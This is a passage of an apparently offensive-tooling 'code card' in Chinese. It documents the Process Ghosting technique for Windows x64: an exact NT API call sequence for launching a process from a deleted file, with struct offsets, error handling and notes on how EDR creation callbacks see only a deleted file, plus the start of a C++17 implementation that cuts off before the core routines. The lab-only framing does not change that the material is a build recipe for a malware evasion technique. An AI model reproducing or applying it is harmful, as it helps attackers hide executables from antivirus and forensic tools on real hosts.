# Process Ghosting（R-C2X-21）
语言/运行时：C++17（MSVC x64） ｜ 平台与架构：Windows 10/11 x64（AMD64，NTFS 卷） ｜ 依赖与版本：Windows SDK 10.0.22621、MSVC 19.3x、`kernel32.lib`、`ntdll.dll`（运行时 `GetProcAddress` 解析） ｜ 前提与权限：仅已授权隔离靶场或自有测试虚拟机；`<PAYLOAD_PE>` 为操作者自备无害 PE32+/AMD64 测试文件，不接触任何既存进程或第三方目标；对自建临时文件具备 `DELETE` 权限，无需 SeDebugPrivilege ｜ 动作：CreateFile(临时文件, DELETE) → 写 payload PE → NtSetInformationFile(FileDispositionInformation) 置删除挂起 → NtCreateSection(SEC_IMAGE) → 关闭文件句柄 → NtCreateProcessEx(Section) → 构造进程参数后 NtCreateThreadEx ｜ 占位符：`<PAYLOAD_PE>`、`<LOG_LEVEL>`、`<CONFIG_FILE>` ｜ 证据状态：文档核对

## 用途与边界

本卡给出 R-C2X-21 的完整可编译 C++17 单文件实现，源文件保存为 `ProcessGhosting.cpp`（UTF-8 无 BOM）。程序在隔离靶场内自己创建一个临时文件，写入自备无害 PE，置删除挂起后由该文件建 `SEC_IMAGE` 节，随即关闭文件句柄完成删除，再以该节调用 `NtCreateProcessEx` 造进程、写入进程参数并用 `NtCreateThreadEx` 起主线程。磁盘上不保留与运行映像对应的可执行文件。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：4 个占位符按 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并，`stderr` 输出 JSON Lines，退出码 0–4，错误短码取 D02 第 5.2 节取值。卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md) 的「代码卡」一节，注释按 [写作规范](../../../../../项目文档/写作规范.md)。本卡只使用 D02 已登记的占位符：`<PAYLOAD_PE>`（path，默认 `./payload/demo.exe`，≤64 MiB）、`<LOG_LEVEL>`（enum，默认 `INFO`）、`<CONFIG_FILE>`（入口，默认 `./cskf.json`）。编译期默认值只是占位符：正式运行必须由命令行、环境变量或 JSON 显式提供 `<PAYLOAD_PE>`，且路径不得落在系统目录或 Program Files 下；只有宏默认值可用或命中系统目录护栏时退出 1（`E_ARG`）。

安全边界与输入条件：

- `<PAYLOAD_PE>` 与临时文件都是操作者自备的无害测试内容（例如自行编译的、只写本地日志后退出的最小控制台 PE）。本卡不提供载荷 PE、不提交二进制或样例 PE，不连接 C2、不下载文件、不绕过或关闭 EDR。禁止对系统进程、PPL/受保护进程、第三方软件、生产主机或他人文件操作。
- 位数一致：本程序、`<PAYLOAD_PE>` 与目标系统均为 AMD64 / PE32+（`IMAGE_FILE_MACHINE_AMD64 = 0x8664`，可选头 `Magic = 0x20B`）。32 位变体在 64 位系统上的兼容性未核对；上游 `process_ghosting/README.md` 明确提示其 32 位版本仅支持 32 位系统，本卡不覆盖该组合。
- 无加载器初始化：`NtCreateProcessEx` 不走 `CreateProcessW` / `NtCreateUserProcess`，内核只建立进程对象与映像节映射，不调用 `LdrpInitializeProcess`，不会解析导入表、不执行 TLS 回调、不初始化 CRT 之外的加载器结构。因此 `<PAYLOAD_PE>` 必须是无外部导入（导入目录、延迟导入目录、CLR 头、TLS 目录均为空）的最小自包含测试 PE；不满足时退出 3（`E_VERIFY`）。
- 文件系统前提：删除挂起是 NTFS 语义；网络共享、FAT/exFAT、ReFS 或其它过滤驱动介入的卷未实测，写卡时回填。
- 异常清理：临时文件在 `NtCreateSection(SEC_IMAGE)` 成功并 `NtClose` 后自动删除；此前失败则取消删除挂起并删除临时文件；`NtCreateProcessEx` 之后、初始线程创建之前失败则终止本卡创建的子进程，不留悬挂进程。

### 调用链关键约定与易错点

1. **`FILE_FLAG_DELETE_ON_CLOSE` 与 `NtSetInformationFile` 的差异**：Win32 `CreateFileW` 的 `FILE_FLAG_DELETE_ON_CLOSE`（对应 `NtCreateFile` 的 `FILE_DELETE_ON_CLOSE` 选项）在打开/创建时就置位删除标记，无法在同一句柄上取消；此后按路径再次打开会失败（`STATUS_DELETE_PENDING`），且对已经映射为 `SEC_IMAGE` 的文件再尝试该标志会返回 `ERROR_SHARING_VIOLATION`。本卡按清单链路先以 `NtCreateFile(..., DELETE | GENERIC_READ | GENERIC_WRITE, FILE_SUPERSEDE, ...)` 创建临时文件并写入 PE，再调用 `NtSetInformationFile(FileDispositionInformation = 13)` 传 `FILE_DISPOSITION_INFORMATION { DeleteFile = TRUE }`；置位时机可控，且在置位前可用 `DeleteFile = FALSE` 取消。WDK 文档提示置位后该句柄只应执行 `NtClose`，故本卡不在置位后写文件（上游 `process_ghosting` 先置位再 `NtWriteFile`，与本卡顺序相反，二者在自有临时文件上都能形成删除挂起，但本卡顺序与 WDK 约束一致）。
2. **`FileDispositionInformationEx` 的用途与标志**：`FileDispositionInformationEx = 64` 接受 `FILE_DISPOSITION_INFORMATION_EX { ULONG Flags }`，常用值 `FILE_DISPOSITION_DO_NOT_DELETE (0x0)`、`FILE_DISPOSITION_DELETE (0x1)`、`FILE_DISPOSITION_POSIX_SEMANTICS (0x2)`、`FILE_DISPOSITION_FORCE_IMAGE_SECTION_CHECK (0x4)`、`FILE_DISPOSITION_ON_CLOSE (0x8)`、`FILE_DISPOSITION_IGNORE_READONLY_ATTRIBUTE (0x10)`。本卡 `--disposition ex` 分支只置 `FILE_DISPOSITION_DELETE`，与经典分支语义等价；不使用 `FILE_DISPOSITION_POSIX_SEMANTICS`（它会改变名字从命名空间消失与数据流可访问的时机）和 `FILE_DISPOSITION_ON_CLOSE`（它把删除推迟到关闭时置位，改变删除挂起窗口）。`FileDispositionInformationEx` 与上述扩展标志的可用起始版本及各 Windows 10/11 build 的行为差异未在靶场核对，写卡时回填。两类调用都要求句柄具备 `DELETE` 权限；映射完成后再置位通常得到 `STATUS_CANNOT_DELETE (0xC0000121)`。
3. **删除挂起、SEC_IMAGE 与关闭句柄的时序**：必须在文件句柄仍打开、且 `SEC_IMAGE` 节尚未建立前完成写入和置删除挂起；随后 `NtCreateSection(&hSection, SECTION_ALL_ACCESS, nullptr, nullptr, PAGE_READONLY, SEC_IMAGE, hFile)`。内存管理器在创建映像节时按 PE 头映射并缓存映像页，此后 `NtClose(hFile)` 最后一个文件句柄关闭，NTFS 完成取消链接，按路径再打开返回 `STATUS_FILE_DELETED (0xC0000123)`；但 `hSection` 仍持有映像，可供 `NtCreateProcessEx` 使用。顺序颠倒（先关文件再建节、或先建节再置删除挂起）分别得到 `STATUS_FILE_DELETED` 与 `STATUS_CANNOT_DELETE`。`SEC_IMAGE` 忽略 `MaximumSize`，页保护由节的映像属性与 PE 节属性决定，不产生私有 RWX 页。
4. **`NtCreateProcessEx` 与 `RTL_USER_PROCESS_PARAMETERS` 构造**：签名为 `NtCreateProcessEx(&hProcess, DesiredAccess, ObjectAttributes, ParentProcess, Flags, SectionHandle, DebugPort, ExceptionPort, InJob)`；`SectionHandle` 传上一步的 `hSection`，`ParentProcess` 传 `NtCurrentProcess()`，`Flags` 用 `PS_INHERIT_HANDLES (0x4)`，`InJob = FALSE`。它不建立正常的命令行、环境与进程参数，需要自己用 `RtlCreateProcessParametersEx(..., RTL_USER_PROC_PARAMS_NORMALIZED)` 生成本地参数块，再把整块 `Length` 字节复制到目标进程**与本地完全相同的虚拟地址**（`VirtualAllocEx` 指定该地址，不允许重定位），以保持归一化块内的 `UNICODE_STRING.Buffer` 与 `Environment` 相对偏移有效；环境块若被引用为独立地址，同样按原地址复制。最后 `NtWriteVirtualMemory` 把远程参数块地址写入子进程 `PEB+0x20`（x64 `ProcessParameters` 偏移），并按需复制环境块。复制失败不能退化为“换地址重写”，那样会使内部偏移全部失效。
5. **`NtCreateThreadEx` 入口定位**：用 `NtQueryInformationProcess(ProcessBasicInformation = 0)` 取子进程 `PebBaseAddress`（`MY_PROCESS_BASIC_INFORMATION` 为 0x30 字节），`NtReadVirtualMemory` 读子进程 PEB，取 `PEB+0x10`（x64 `ImageBaseAddress`），入口 `EA = ImageBaseAddress + OptionalHeader.AddressOfEntryPoint (PE32+ 可选头 +0x10)`。不能直接用 `<PAYLOAD_PE>` 的 `OptionalHeader.ImageBase`：映像节的实际加载基址应以后续 PEB 为准。随后 `NtCreateThreadEx(&hThread, ..., hProcess, (PVOID)EA, nullptr, 0, 0, 0, 0, nullptr)` 创建唯一初始线程，`Argument` 传空；CRT 启动代码从 `PEB.ProcessParameters` 取命令行与环境。若未写参数或写入位置错误，线程会在 CRT 初始化阶段访问空指针并异常退出。
6. **Windows 10/11 行为差异与限制**：`PsSetCreateProcessNotifyRoutineEx` 实际在首个线程创建时触发，此时文件已删除，回调中的 `PS_CREATE_NOTIFY_INFO.FileObject` 指向已删文件且 `FileOpenNameAvailable` 常为假；不同 build 对 `ImageFileName`、`CommandLine` 与 `FileObject` 的填充可能有差异，写卡时回填。`SEC_IMAGE` 映射通常按 PE 首选基址进行，本卡不处理重定位（无加载器且未做 `.reloc` 修正），仅当 PEB 基址与首选基址相同时天然可用；基址不等时的重定位需求写卡时回填。启用 VBS/HVCI、ASR 规则或 EDR 内核回调的环境可能拦截 `NtSetInformationFile` + `NtCreateSection(SEC_IMAGE)` + `NtCreateProcessEx` 序列，未实测，写卡时回填。
7. **失败分支要点**：`NtCreateFile` 失败常见于路径不可写或文件被占（4 `E_PERM` 或 2）；`NtWriteFile` 短写归 3（`E_VERIFY`）；置删除挂起返回 `STATUS_CANNOT_DELETE (0xC0000121)` 归 3；`NtCreateSection` 返回 `STATUS_INVALID_IMAGE_FORMAT (0xC000007B)` 归 3；`NtCreateProcessEx` 返回 `STATUS_IMAGE_MACHINE_TYPE_MISMATCH (0xC0000454)` 归 3；参数块无法在原地分配归 2（`E_INTERNAL`）；子进程退出码非 0 归 2；等待超时则 `TerminateProcess` 本卡创建的测试子进程并归 2（`E_TIMEOUT`）。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<PAYLOAD_PE>` | path，默认 `./payload/demo.exe`；≤64 MiB；不提交二进制 | `payload_pe` | `CSKF_PAYLOAD_PE` | `CSKF_PAYLOAD_PE_DEFAULT` | `--payload` | 写入临时文件并由 `SEC_IMAGE` 映射的自备无害测试 PE，须为 AMD64 PE32+ 且无外部导入 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别，低于该级别的日志不写 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象 |

本卡自有的程序选项（不是 D02 占位符）：`--wait-ms 1000..600000`（默认 `5000`）、`--disposition classic|ex`（默认 `classic`，选择 `FileDispositionInformation` 或 `FileDispositionInformationEx`）、`--selftest`（只校验配置合并、路径护栏与 PE 头，不创建临时文件或进程）、`--help`（打印用法退出 0）。合并优先级为 `命令行 > CSKF_* > JSON > 编译期宏`；`<PAYLOAD_PE>` 必须至少来自命令行、环境变量或 JSON，只有编译期默认值可用时退出 1（`E_ARG`）。`--wait-ms` 非整数或越界归 1（`E_ARG`）；JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象归 3（`E_JSON`）；字段类型不符归 3（`E_VERIFY`）；显式指定的配置文件不存在归 1（`E_ARG`）。环境变量复制进子进程前会过滤 `CSKF_*` 前缀，避免靶场注入值进入子进程环境。

隔离靶场用的 `cskf.json` 示例（仅本卡字段）：

```json
{
  "payload_pe": "./payload/demo.exe",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场的临时目录使用；`payload_pe` 换成操作者自备无害测试 PE，须为 AMD64 PE32+、无外部导入，且路径不得位于系统目录或 Program Files；该文件不含真实地址、凭据与主机信息，测试后删除，不提交入库；非 ASCII 路径建议经此 JSON 提供。
检测/噪声：读取配置文件本身不产生目标侧改动；`config.loaded` 只记规范化路径与日志级别，未知字段只记一次计数告警，不打印字段名与字段值。

日志字段按 D02 第 4 节：`ts`（RFC 3339 UTC 毫秒，带 `Z`）、`level`、`component`（固定 `ghost`）、`event`、`session_id`（固定空串）、`task_id`（固定空串）、`rc`（0–4）、`msg`（单行 ≤256 字符），可选 `err`、`bytes`、`duration_ms`。事件名：`config.load`、`config.loaded`、`config.unknown`、`fatal`、`selftest.begin`、`selftest.log`、`selftest.ok`、`api.resolved`、`pe.checked`、`file.created`、`file.written`、`file.disposition`、`section.created`、`file.deleted`、`process.created`、`peb.read`、`params.ready`、`thread.created`、`process.exited`、`terminate.ok`。

一条虚构的成功流程日志示例（时间戳、路径与字节数均为示意值，不是实测输出；实际日志中反斜杠按 JSON 转义为 `\\`）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"ghost","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: payload=C:\\CSKF\\lab\\demo.exe wait_ms=5000 disposition=classic log_level=INFO"}
{"ts":"2026-12-22T08:00:00.131Z","level":"INFO","component":"ghost","event":"file.disposition","session_id":"","task_id":"","rc":0,"msg":"delete pending set via FileDispositionInformation"}
{"ts":"2026-12-22T08:00:00.134Z","level":"INFO","component":"ghost","event":"file.deleted","session_id":"","task_id":"","rc":0,"msg":"file handle closed; deletion completed"}
{"ts":"2026-12-22T08:00:00.136Z","level":"INFO","component":"ghost","event":"process.created","session_id":"","task_id":"","rc":0,"msg":"process created from section: pid=1234"}
{"ts":"2026-12-22T08:00:00.210Z","level":"INFO","component":"ghost","event":"process.exited","session_id":"","task_id":"","rc":0,"msg":"ghost process exited: exit_code=0"}
```
条件：日志中的路径、基址与 PID 只用于说明字段含义，不记入正式卡文档或提交记录；`stderr` 重定向到文件时只保留在当前用户可读写的隔离目录，测试后删除。
检测/噪声：日志只含路径、PE 元信息、NTSTATUS、Win32 错误码、读写字节数与退出码，不写 PE 内容、哈希原文或任何凭据；按 D02 第 4.3 节脱敏。

下面给出完整、自包含、可直接用 MSVC x64 编译的单文件 C++17 源码（不依赖自定义头文件，不在源码中硬编码真实地址与占位符对应值）。

```cpp
// Process Ghosting（R-C2X-21）：仅隔离靶场、仅自备无害 AMD64 PE32+ 测试文件。
// 依赖 Windows SDK 10.0.22621 / MSVC 19.3x / kernel32.lib；ntdll 导出运行时解析。
// 构建：cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 /D_CRT_SECURE_NO_WARNINGS ProcessGhosting.cpp kernel32.lib
#include <windows.h>
#include <winnt.h>
#include <algorithm>
#include <cctype>
#include <chrono>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <cwchar>
#include <fstream>
#include <iterator>
#include <map>
#include <string>
#include <vector>

// 编译期默认值只是 D02 占位符；正式运行须由命令行 / CSKF_* 环境变量 / JSON 显式提供。
#ifndef CSKF_PAYLOAD_PE_DEFAULT
#define CSKF_PAYLOAD_PE_DEFAULT "./payload/demo.exe"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif

// ---- 未公开/内核态头文件常量与最小结构体定义（不引入 winternl.h，避免与 SDK 类型冲突） ----
constexpr int FileDispositionInformation = 13;
constexpr int FileDispositionInformationEx = 64;
constexpr ULONG FILE_DISPOSITION_DELETE = 0x00000001; // 仅置删除挂起，不用 POSIX/ON_CLOSE 变体
constexpr ULONG RTL_USER_PROC_PARAMS_NORMALIZED = 0x00000001;
constexpr ULONG PS_INHERIT_HANDLES = 0x00000004;
constexpr ULONG SEC_IMAGE = 0x00100000;
constexpr NTSTATUS STATUS_SUCCESS = (NTSTATUS)0x00000000;
constexpr NTSTATUS STATUS_INFO_LENGTH_MISMATCH = (NTSTATUS)0xC0000004;
constexpr NTSTATUS STATUS_INVALID_PARAMETER = (NTSTATUS)0xC000000D;
constexpr NTSTATUS STATUS_ACCESS_DENIED = (NTSTATUS)0xC0000022;
constexpr NTSTATUS STATUS_SHARING_VIOLATION = (NTSTATUS)0xC0000043;
constexpr NTSTATUS STATUS_DELETE_PENDING = (NTSTATUS)0xC0000056;
constexpr NTSTATUS STATUS_INVALID_IMAGE_FORMAT = (NTSTATUS)0xC000007B;
constexpr NTSTATUS STATUS_CANNOT_DELETE = (NTSTATUS)0xC0000121;
constexpr NTSTATUS STATUS_FILE_DELETED = (NTSTATUS)0xC0000123;
constexpr NTSTATUS STATUS_IMAGE_MACHINE_TYPE_MISMATCH = (NTSTATUS)0xC0000454;

// OBJECT_ATTRIBUTES：InitializeObjectAttributes 的等价手写形式，Local 参数名在内核文档中的对应项。
struct MY_OBJECT_ATTRIBUTES {
    ULONG Length;
    HANDLE RootDirectory;
    PUNICODE_STRING ObjectName;
    ULONG Attributes;
    PVOID SecurityDescriptor;
    PVOID SecurityQualityOfService;
};
inline void myInitObjAttr(MY_OBJECT_ATTRIBUTES& oa, PUNICODE_STRING name) {
    oa.Length = sizeof(oa); oa.RootDirectory = nullptr; oa.ObjectName = name;
    oa.Attributes = OBJ_CASE_INSENSITIVE; oa.SecurityDescriptor = nullptr;
    oa.SecurityQualityOfService = nullptr;
}
struct MY_IO_STATUS_BLOCK {
    union { NTSTATUS Status; ULONG_PTR Pointer; };
    ULONG_PTR Information; // 对 NtWriteFile 为实际写入字节数
};
// sizeof 必须为 4：内核按 FILE_DISPOSITION_INFORMATION（BOOLEAN + 3 字节填充）解析
struct MY_FILE_DISPOSITION_INFORMATION { BOOLEAN DeleteFile; BYTE Reserved[3]; };
struct MY_FILE_DISPOSITION_INFORMATION_EX { ULONG Flags; };
struct MY_LARGE_INTEGER { LONGLONG QuadPart; }; // 与 LARGE_INTEGER 布局一致，供偏移量参数使用

// x64 PROCESS_BASIC_INFORMATION（0x30 字节）：PebBaseAddress 在 +0x08。
struct MY_PROCESS_BASIC_INFORMATION {
    NTSTATUS ExitStatus;             // +0x00
    PVOID PebBaseAddress;            // +0x08
    ULONG_PTR AffinityMask;          // +0x10
    LONG BasePriority;               // +0x18
    ULONG_PTR UniqueProcessId;       // +0x20
    ULONG_PTR InheritedFromUniqueProcessId; // +0x28
};
// x64 PEB 前 0x28 字节：ImageBaseAddress +0x10，ProcessParameters +0x20。
struct MY_PEB {
    BOOLEAN InheritedAddressSpace, ReadImageFileExecOptions, BeingDebugged, Spare;
    PVOID Mutant;            // +0x08
    PVOID ImageBaseAddress;  // +0x10
    PVOID Ldr;               // +0x18
    PVOID ProcessParameters; // +0x20
};
// x64 RTL_USER_PROCESS_PARAMETERS 前 0x88 字节：Length +0x04，Environment +0x80。
struct MY_RTL_DRIVE_LETTER_CURDIR {
    USHORT Flags, Length; ULONG Time; UNICODE_STRING DosPath; // 共 0x18 字节
};
struct MY_RTL_USER_PROCESS_PARAMETERS {
    ULONG MaximumLength, Length, Flags, DebugFlags; // +0x00..+0x0F
    HANDLE ConsoleHandle;                           // +0x10
    ULONG ConsoleFlags;                             // +0x18（后跟 4 字节对齐填充）
    HANDLE StandardInput, StandardOutput, StandardError; // +0x20..+0x38
    MY_RTL_DRIVE_LETTER_CURDIR CurrentDirectory;    // +0x38
    UNICODE_STRING DllPath, ImagePathName, CommandLine; // +0x50..+0x80
    PVOID Environment;                              // +0x80
};

// ---- 日志与编码工具：stderr JSON Lines，字段按 D02 第 4 节 ----
int g_minLevel = 1; // DEBUG=0, INFO=1, WARN=2, ERROR=3
std::string wideToUtf8(const std::wstring& w) {
    if (w.empty()) return "";
    int n = WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), nullptr, 0, nullptr, nullptr);
    std::string out((size_t)(n > 0 ? n : 0), '\0');
    if (n > 0) WideCharToMultiByte(CP_UTF8, 0, w.c_str(), (int)w.size(), &out[0], n, nullptr, nullptr);
    return out;
}
std::wstring utf8ToWide(const std::string& s) {
    if (s.empty()) return L"";
    int n = MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), (int)s.size(), nullptr, 0);
    if (n <= 0) return L"";
    std::wstring out((size_t)n, L'\0');
    MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.c_str(), (int)s.size(), &out[0], n);
    return out;
}
std::string jsonEscape(const std::string& s) {
    static const char* hex = "0123456789abcdef";
    std::string out; out.reserve(s.size() + 8);
    for (unsigned char c : s) {
        if (c == '"' || c == '\\') { out.push_back('\\'); out.push_back((char)c); }
        else if (c < 0x20) { out += "\\u00"; out.push_back(hex[c >> 4]); out.push_back(hex[c & 0xF]); }
        else out.push_back((char)c); // 合法 UTF-8 多字节原样输出
    }
    if (out.size() > 256) out.resize(256); // msg 单行 ≤256 字符
    return out;
}
std::string utcNowIsoMs() {
    FILETIME ft; GetSystemTimePreciseAsFileTime(&ft);
    uint64_t ticks = ((uint64_t)ft.dwHighDateTime << 32) | ft.dwLowDateTime;
    uint64_t sec = ticks / 10000000ULL - 11644473600ULL;
    uint64_t ms = (ticks / 10000ULL) % 1000ULL;
    time_t t = (time_t)sec; struct tm gmt; gmtime_s(&gmt, &t);
    char buf[40]; std::snprintf(buf, sizeof(buf), "%04d-%02d-%02dT%02d:%02d:%02d.%03lluZ",
        gmt.tm_year + 1900, gmt.tm_mon + 1, gmt.tm_mday, gmt.tm_hour, gmt.tm_min, gmt.tm_sec,
        (unsigned long long)ms);
    return buf;
}
void logLine(const char* level, int lv, const char* event, int rc, const std::string& msg,
             const char* err = nullptr, long long bytes = -1, long long durationMs = -1) {
    if (lv < g_minLevel) return;
    std::fprintf(stderr, "{\"ts\":\"%s\",\"level\":\"%s\",\"component\":\"ghost\","
        "\"event\":\"%s\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":%d,\"msg\":\"%s\"",
        utcNowIsoMs().c_str(), level, event, rc, jsonEscape(msg).c_str());
    if (err) std::fprintf(stderr, ",\"err\":\"%s\"", jsonEscape(err).c_str());
    if (bytes >= 0) std::fprintf(stderr, ",\"bytes\":%lld", bytes);
    if (durationMs >= 0) std::fprintf(stderr, ",\"duration_ms\":%lld", durationMs);
    std::fprintf(stderr, "}\n");
}
#define LOG(LV, EVT, RC, MSG, ...) logLine(#LV, LV##_LV, EVT, RC, MSG, ##__VA_ARGS__)
constexpr int DEBUG_LV = 0, INFO_LV = 1, WARN_LV = 2, ERROR_LV = 3;

// ---- 严格 JSON 解析：拒绝 BOM、非 UTF-8、重复键、尾随内容；只取本卡字段 ----
struct JVal {
    enum Type { Null, Bool, Number, String, Array, Object } type = Null;
    std::string str;
    std::vector<JVal> arr;
    std::map<std::string, JVal> obj;
};
class JsonParser {
    const std::string& s_; size_t i_ = 0;
    void ws() { while (i_ < s_.size() && (s_[i_] == ' ' || s_[i_] == '\t' || s_[i_] == '\n' || s_[i_] == '\r')) ++i_; }
    static void appendUtf8(std::string& out, uint32_t cp) {
        if (cp < 0x80) out.push_back((char)cp);
        else if (cp < 0x800) { out.push_back((char)(0xC0 | (cp >> 6))); out.push_back((char)(0x80 | (cp & 0x3F))); }
        else if (cp < 0x10000) { out.push_back((char)(0xE0 | (cp >> 12))); out.push_back((char)(0x80 | ((cp >> 6) & 0x3F))); out.push_back((char)(0x80 | (cp & 0x3F))); }
        else { out.push_back((char)(0xF0 | (cp >> 18))); out.push_back((char)(0x80 | ((cp >> 12) & 0x3F))); out.push_back((char)(0x80 | ((cp >> 6) & 0x3F))); out.push_back((char)(0x80 | (cp & 0x3F))); }
    }
    bool hex4(uint32_t& v) {
        if (i_ + 4 > s_.size()) return false; v = 0;
        for (int k = 0; k < 4; ++k) {
            char c = s_[i_++]; v <<= 4;
            if (c >= '0' && c <= '9') v |= (uint32_t)(c - '0');
            else if (c >= 'a' && c <= 'f') v |= (uint32_t)(c - 'a' + 10);
            else if (c >= 'A' && c <= 'F') v |= (uint32_t)(c - 'A' + 10);
            else return false;
        }
        return true;
    }
    bool str(std::string& out) {
        if (i_ >= s_.size() || s_[i_] != '"') return false; ++i_; out.clear();
        while (i_ < s_.size()) {
            unsigned char c = (unsigned char)s_[i_++];
            if (c == '"') return true;
            if (c < 0x20) return false;
            if (c != '\\') { out.push_back((char)c); continue; }
            if (i_ >= s_.size()) return false;
            char e = s_[i_++];
            switch (e) {
            case '"': case '\\': case '/': out.push_back(e); break;
            case 'b': out.push_back('\b'); break; case 'f': out.push_back('\f'); break;
            case 'n': out.push_back('\n'); break; case 'r': out.push_back('\r'); break;
            case 't': out.push_back('\t'); break;
            case 'u': {
                uint32_t cp = 0; if (!hex4(cp)) return false;
                if (cp >= 0xD800 && cp <= 0xDBFF) { // 代理对：必须紧跟低位代理
                    if (i_ + 2 > s_.size() || s_[i_] != '\\' || s_[i_ + 1] != 'u') return false;
                    i_ += 2; uint32_t lo = 0; if (!hex4(lo) || lo < 0xDC00 || lo > 0xDFFF) return false;
                    cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
                } else if (cp >= 0xDC00 && cp <= 0xDFFF) return false;
                appendUtf8(out, cp); break;
            }
            default: return false;
            }
        }
        return false;
    }
    bool num() {
        size_t start = i_;
        if (i_ < s_.size() && s_[i_] == '-') ++i_;
        if (i_ >= s_.size() || !isdigit((unsigned char)s_[i_])) return false;
        if (s_[i_] == '0') ++i_; else while (i_ < s_.size() && isdigit((unsigned char)s_[i_])) ++i_;
        if (i_ < s_.size() && s_[i_] == '.') { ++i_; if (i_ >= s_.size() || !isdigit((unsigned char)s_[i_])) return false; while (i_ < s_.size() && isdigit((unsigned char)s_[i_])) ++i_; }
        if (i_ < s_.size() && (s_[i_] == 'e' || s_[i_] == 'E')) { ++i_; if (i_ < s_.size() && (s_[i_] == '+' || s_[i_] == '-')) ++i_; if (i_ >= s_.size() || !isdigit((unsigned char)s_[i_])) return false; while (i_ < s_.size() && isdigit((unsigned char)s_[i_])) ++i_; }
        return i_ > start;
    }
    bool lit(const char* t) { size_t n = std::strlen(t); if (s_.compare(i_, n, t) != 0) return false; i_ += n; return true; }
    bool value(JVal& out, int depth) {
        if (depth > 32) return false; ws(); if (i_ >= s_.size()) return false;
        char c = s_[i_];
        if (c == '{') {
            ++i_; out.type = JVal::Object; ws();
            if (i_ < s_.size() && s_[i_] == '}') { ++i_; return true; }
            while (true) {
                ws(); std::string key; if (!str(key)) return false; ws();
                if (i_ >= s_.size() || s_[i_] != ':') return false; ++i_;
                JVal v; if (!value(v, depth + 1)) return false;
                if (!out.obj.emplace(key, std::move(v)).second) return false; // 重复键 → E_JSON
                ws(); if (i_ >= s_.size()) return false;
                if (s_[i_] == ',') { ++i_; continue; }
                if (s_[i_] == '}') { ++i_; return true; }
                return false;
            }
        }
        if (c == '[') {
            ++i_; out.type = JVal::Array; ws();
            if (i_ < s_.size() && s_[i_] == ']') { ++i_; return true; }
            while (true) {
                JVal v; if (!value(v, depth + 1)) return false; out.arr.push_back(std::move(v));
                ws(); if (i_ >= s_.size()) return false;
                if (s_[i_] == ',') { ++i_; continue; }
                if (s_[i_] == ']') { ++i_; return true; }
                return false;
            }
        }
        if (c == '"') { out.type = JVal::String; return str(out.str); }
        if (c == 't') { if (!lit("true")) return false; out.type = JVal::Bool; return true; }
        if (c == 'f') { if (!lit("false")) return false; out.type = JVal::Bool; return true; }
        if (c == 'n') { if (!lit("null")) return false; out.type = JVal::Null; return true; }
        out.type = JVal::Number; return num();
    }
public:
    explicit JsonParser(const std::string& s) : s_(s) {}
    bool parse(JVal& out) { if (!value(out, 0)) return false; ws(); return i_ == s_.size(); }
};

// ---- 配置合并（命令行 > 环境变量 > JSON > 编译宏）与路径护栏 ----
struct Config {
    std::wstring payload, configPath;
    int logLevel = 1; DWORD waitMs = 5000;
    bool selftest = false, payloadExplicit = false, configExplicit = false;
    int dispositionEx = 0; // 0=FileDispositionInformation, 1=FileDispositionInformationEx
};
bool startsWithI(const std::wstring& s, const std::wstring& p) {
    return s.size() >= p.size() && _wcsnicmp(s.c_str(), p.c_str(), p.size()) == 0;
}
bool pathGuard(const std::wstring& raw, std::wstring& full, std::string& err) {
    if (raw.empty() || raw.size() > 260 || raw.find(L"..") != std::wstring::npos) { err = "E_ARG: path length or traversal"; return false; }
    if (raw.size() >= 2 && raw[0] == L'\\' && raw[1] == L'\\') { err = "E_ARG: UNC/device path rejected"; return false; }
    wchar_t buf[MAX_PATH * 2]; DWORD n = GetFullPathNameW(raw.c_str(), MAX_PATH * 2, buf, nullptr);
    if (n == 0 || n >= MAX_PATH * 2) { err = "E_ARG: GetFullPathNameW failed"; return false; }
    full.assign(buf, n);
    wchar_t sysDir[MAX_PATH], winDir[MAX_PATH], pf[MAX_PATH], pf86[MAX_PATH];
    GetSystemDirectoryW(sysDir, MAX_PATH); GetWindowsDirectoryW(winDir, MAX_PATH);
    GetEnvironmentVariableW(L"ProgramFiles", pf, MAX_PATH); GetEnvironmentVariableW(L"ProgramFiles(x86)", pf86, MAX_PATH);
    if (startsWithI(full, sysDir) || startsWithI(full, winDir) ||
        (pf[0] && startsWithI(full, pf)) || (pf86[0] && startsWithI(full, pf86))) {
        err = "E_ARG: path under system or Program Files"; return false; // 禁止触碰系统目录
    }
    return true;
}
int parseLevel(const std::string& s) {
    if (s == "DEBUG") return 0; if (s == "INFO") return 1;
    if (s == "WARN") return 2; if (s == "ERROR") return 3; return -1;
}
